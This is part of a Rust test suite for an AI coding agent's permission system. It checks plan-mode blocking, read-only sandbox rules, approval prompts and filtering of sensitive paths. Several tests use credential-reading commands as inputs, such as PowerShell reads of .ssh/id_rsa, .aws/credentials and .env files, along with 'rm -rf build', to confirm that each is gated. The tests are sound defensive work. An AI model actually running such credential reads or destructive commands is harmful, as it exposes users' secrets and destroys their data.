        p.enter_plan();
        for command in ["ls", "ls 2>/dev/null", "git status", "go env GOROOT"] {
            let error = p
                .check_call_with_execution("bash", &bash(command), 0, execution, None)
                .await
                .unwrap_err();
            assert!(
                error.contains("cannot run in a read-only sandbox"),
                "{command}: {error}"
            );
        }
        assert_eq!(approver.ask_count(), 0);
    }

    /// Without a configured workspace sandbox, Plan Bash uses the static
    /// read-only classifier: known read-only queries (including `/dev/null`
    /// discards) pass, unrecognized commands get the exploration hint, and
    /// ambiguous descriptor targets stay blocked (plan 308).
    #[tokio::test]
    async fn plan308_without_workspace_sandbox_uses_static_readonly() {
        let fixture = tempfile::tempdir().unwrap();
        let root = fixture.path().canonicalize().unwrap();
        let approver = ScriptedApprover::new(vec![]);
        let p = Permissions::new(
            Mode::Manual,
            &rules(&[], &[], &[]),
            root.clone(),
            Some(approver.clone()),
        )
        .unwrap();
        let execution = crate::sandbox::ExecutionContext::sandboxed(None);
        p.enter_plan();
        for command in ["ls", "ls 2>/dev/null", "git status"] {
            assert_eq!(
                p.check_call_with_execution("bash", &bash(command), 0, execution, None)
                    .await
                    .unwrap(),
                Verdict {
                    sandbox: SandboxPlan::None,
                    ..Verdict::default()
                },
                "{command}"
            );
        }
        let error = p
            .check_call_with_execution("bash", &bash("go env GOROOT"), 0, execution, None)
            .await
            .unwrap_err();
        assert!(
            error.contains("cannot run in a read-only sandbox"),
            "{error}"
        );
        for command in ["echo x >& -", "echo x >& \"-\""] {
            let error = p
                .check_call_with_execution("bash", &bash(command), 0, execution, None)
                .await
                .unwrap_err();
            assert!(error.contains("plan mode"), "{command}: {error}");
        }
        assert_eq!(approver.ask_count(), 0);
    }

    /// Plan mode sits above safety: a destructive command is a flat "no", not a
    /// "[destructive] approve?" prompt. A deny rule still wins over the mode.
    #[tokio::test]
    async fn plan_mode_blocks_destructive_before_asking_but_deny_still_wins() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(
            Mode::Plan,
            rules(&[], &["bash(git push *)"], &[]),
            approver.clone(),
        );
        let err = p.check("bash", &bash("rm -rf build"), 0).await.unwrap_err();
        assert!(err.contains("plan mode"), "{err}");
        assert_eq!(
            approver.ask_count(),
            0,
            "no [destructive] prompt in plan mode"
        );
        // Deny is checked before the plan gate, so its message is the one seen.
        let err = p
            .check("bash", &bash("git push origin main"), 0)
            .await
            .unwrap_err();
        assert!(err.contains("deny permission rule"), "{err}");
    }

    /// exit_plan_mode's approval step: approve → leave plan mode restoring the
    /// pre-plan mode; deny → stay in plan mode. set_mode records the mode plan
    /// was entered from.
    #[tokio::test]
    async fn confirm_exit_plan_switches_back_or_stays() {
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once), Decision::Deny]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        // Enter plan from bypass: that becomes the restore target.
        p.set_mode(Mode::Bypass);
        p.set_mode(Mode::Plan);
        assert_eq!(p.mode(), Mode::Plan);

        assert_eq!(
            p.confirm_exit_plan("the plan", 0).await,
            PlanExitOutcome::Approved(Mode::Bypass)
        );
        assert_eq!(p.mode(), Mode::Bypass, "restored the pre-plan mode");
        // The approver saw the plan text, tagged as a plan — not as a diff,
        // which is what every frontend used to assume a preview was.
        assert_eq!(
            approver.asked()[0].preview,
            Some(ConfirmPreview::Plan("the plan".into()))
        );

        // Back into plan, this time deny: stay put.
        p.set_mode(Mode::Plan);
        assert_eq!(
            p.confirm_exit_plan("v2", 0).await,
            PlanExitOutcome::Declined
        );
        assert_eq!(p.mode(), Mode::Plan, "denied exit keeps plan mode");
    }

    /// A No on a plan (plan 216) is its own outcome — the tool ends the turn on
    /// it — and leaves plan mode exactly as a decline does.
    #[tokio::test]
    async fn confirm_exit_plan_reports_a_stop_and_stays_in_plan() {
        let approver = ScriptedApprover::new(vec![Decision::Stop]);
        let p = gate(Mode::Plan, rules(&[], &[], &[]), approver);
        assert_eq!(
            p.confirm_exit_plan("the plan", 0).await,
            PlanExitOutcome::Stopped
        );
        assert_eq!(p.mode(), Mode::Plan);
    }

    /// A construction-time plan mode restores to manual on exit (no prior mode).
    #[tokio::test]
    async fn confirm_exit_plan_restores_manual_when_started_in_plan() {
        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let p = gate(Mode::Plan, rules(&[], &[], &[]), approver.clone());
        assert_eq!(
            p.confirm_exit_plan("plan", 0).await,
            PlanExitOutcome::Approved(Mode::Manual)
        );
    }

    /// No approver (headless): exit is reported as blocked, not silently taken.
    #[tokio::test]
    async fn confirm_exit_plan_without_approver_reports_no_approver() {
        let p = Permissions::new(
            Mode::Plan,
            &PermissionRules::default(),
            PathBuf::from("/work/proj"),
            None,
        )
        .unwrap();
        assert_eq!(
            p.confirm_exit_plan("plan", 0).await,
            PlanExitOutcome::NoApprover
        );
        assert_eq!(p.mode(), Mode::Plan, "still in plan mode");
    }

    /// A rebased gate (a worktree sub-agent) shares the session mode: a mode
    /// change on the base is seen through the rebased copy, and vice versa.
    #[test]
    fn rebased_shares_the_session_mode() {
        let approver = ScriptedApprover::new(vec![]);
        let base = gate(Mode::Manual, rules(&[], &[], &[]), approver);
        let sub = base.for_workspace(crate::project::WorkspaceIdentity::resolve(Path::new(
            "/work/tree",
        )));
        base.set_mode(Mode::Plan);
        assert_eq!(
            sub.mode(),
            Mode::Plan,
            "mode change propagates to the rebase"
        );
        sub.set_mode(Mode::Manual);
        assert_eq!(base.mode(), Mode::Manual, "and back the other way");
    }

    /// The contract MCP integration relies on: an unknown (external) tool
    /// name defaults to asking; "allow for session" caches by whole tool
    /// name; the suggested persistent rule is the tool name and parses back.
    #[tokio::test]
    async fn mcp_style_tools_ask_by_default_and_remember_by_name() {
        let approver =
            ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::WorkspaceSession)]);
        let p = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(ok(&p, "memory__create_entities", json!({"k": "v"})).await);
        let asked = approver.asked();
        assert_eq!(
            asked[0].remember_rules,
            Some(vec!["memory__create_entities".to_string()])
        );
        assert!(parse_rule("memory__create_entities").is_ok());

        // Session-cached now; a different tool on the same server still asks.
        assert!(ok(&p, "memory__create_entities", json!({})).await);
        assert!(!ok(&p, "memory__delete_entities", json!({})).await);
        assert_eq!(approver.ask_count(), 2);

        // An allow rule by qualified name skips the approver entirely.
        let approver2 = ScriptedApprover::new(vec![]);
        let p2 = gate(
            Mode::Manual,
            rules(&["memory__create_entities"], &[], &[]),
            approver2.clone(),
        );
        assert!(ok(&p2, "memory__create_entities", json!({})).await);
        assert_eq!(approver2.ask_count(), 0);
    }

    #[tokio::test]
    async fn powershell_opaque_permission_truth_table_is_fail_closed() {
        let input = json!({"command": "Get-ChildItem"});

        let approver = ScriptedApprover::new(vec![]);
        let plan = gate(Mode::Plan, rules(&[], &[], &[]), approver.clone());
        let error = plan.check("powershell", &input, 0).await.unwrap_err();
        assert!(error.contains("plan mode"), "{error}");
        assert_eq!(approver.ask_count(), 0);

        {
            let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
            let permissions = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
            assert!(permissions.check("powershell", &input, 0).await.is_ok());
            assert_eq!(approver.ask_count(), 1, "manual 必须审批");
            let request = &approver.asked()[0];
            assert_eq!(request.remember_rules, None);
            assert!(
                request
                    .description
                    .contains("[unclassified PowerShell] powershell: Get-ChildItem")
            );
        }

        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let permissions = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(
            permissions
                .check_call("powershell", &input, 0, /*sandbox_auto_allow*/ true)
                .await
                .is_ok()
        );
        assert_eq!(approver.ask_count(), 1, "sandbox auto-allow never applies");
    }

    #[tokio::test]
    async fn powershell_whole_tool_rules_and_nonremembering_decisions() {
        let input = json!({"command": "Set-Content x y"});

        let approver = ScriptedApprover::new(vec![]);
        let denied = gate(
            Mode::Manual,
            rules(&[], &["powershell"], &[]),
            approver.clone(),
        );
        assert!(denied.check("powershell", &input, 0).await.is_err());
        assert_eq!(approver.ask_count(), 0);

        let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
        let asked = gate(
            Mode::Manual,
            rules(&["powershell"], &[], &["powershell"]),
            approver.clone(),
        );
        assert!(asked.check("powershell", &input, 0).await.is_ok());
        assert_eq!(approver.ask_count(), 1, "ask outranks whole-tool allow");

        let approver = ScriptedApprover::new(vec![]);
        let allowed = gate(
            Mode::Manual,
            rules(&["powershell"], &[], &[]),
            approver.clone(),
        );
        assert!(allowed.check("powershell", &input, 0).await.is_ok());
        assert_eq!(approver.ask_count(), 0);

        let approver = ScriptedApprover::new(vec![
            Decision::Allow(ApprovalScope::Once),
            Decision::Allow(ApprovalScope::Once),
        ]);
        let permissions = gate(Mode::Manual, rules(&[], &[], &[]), approver.clone());
        assert!(permissions.check("powershell", &input, 0).await.is_ok());
        assert!(permissions.check("powershell", &input, 0).await.is_ok());
        assert_eq!(
            approver.ask_count(),
            2,
            "opaque PowerShell is neither cached nor persisted"
        );
        assert!(
            approver
                .asked()
                .iter()
                .all(|request| request.remember_rules.is_none())
        );
    }

    #[tokio::test]
    async fn powershell_sensitive_windows_paths_require_approval_in_manual() {
        for command in [
            r"Get-Content $env:USERPROFILE\.ssh\id_rsa",
            r"Get-Content $HOME/.aws/credentials",
            r"Get-Content C:\Users\me\.env.production",
            r"Get-Content ${env:USERPROFILE}/.kloop/config.toml",
            r"Get-Content .ssh/id_rsa",
            r"Get-Content .env.local",
        ] {
            let approver = ScriptedApprover::new(vec![Decision::Allow(ApprovalScope::Once)]);
            let permissions = gate(
                Mode::Manual,
                rules(&["powershell"], &[], &[]),
                approver.clone(),
            );
            assert!(
                permissions
                    .check("powershell", &json!({"command": command}), 0)
                    .await
                    .is_ok()
            );
            assert_eq!(approver.ask_count(), 1, "{command}");
            let request = &approver.asked()[0];
            assert!(request.description.contains("[sensitive PowerShell path]"));
            assert_eq!(request.remember_rules, None);
        }
    }

    #[tokio::test]
    async fn read_path_blocked_hides_sensitive_and_read_deny_paths() {
        let approver = ScriptedApprover::new(vec![]);
        let p = gate(
            Mode::Manual,
            rules(&[], &["read_file(**/*.pem)"], &[]),
            approver.clone(),
        );
        let b = |path: &str| p.read_path_blocked(Path::new(path));
        // sensitive list — filtered whatever the deny rules say
        assert!(b("/work/proj/.env"));
        assert!(b("/work/proj/config/.env.local"));
        assert!(b("/work/proj/.ssh/id_rsa"));
        // read_file deny glob — matched via the cwd-relative path
        assert!(b("/work/proj/certs/server.pem"));
        assert!(b("/work/proj/secret.pem"));
        // ordinary readable files pass
        assert!(!b("/work/proj/src/main.rs"));
        assert!(!b("/work/proj/notes.txt"));

        // whole-tool `read_file` deny hides every path (grep can't read what
        // read_file can't); `--mock`/tests (`allow_all`) filter nothing.
        let p = gate(Mode::Manual, rules(&[], &["read_file"], &[]), approver);
        assert!(p.read_path_blocked(Path::new("/work/proj/src/main.rs")));
        assert!(!Permissions::allow_all().read_path_blocked(Path::new("/x/.env")));
    }
}
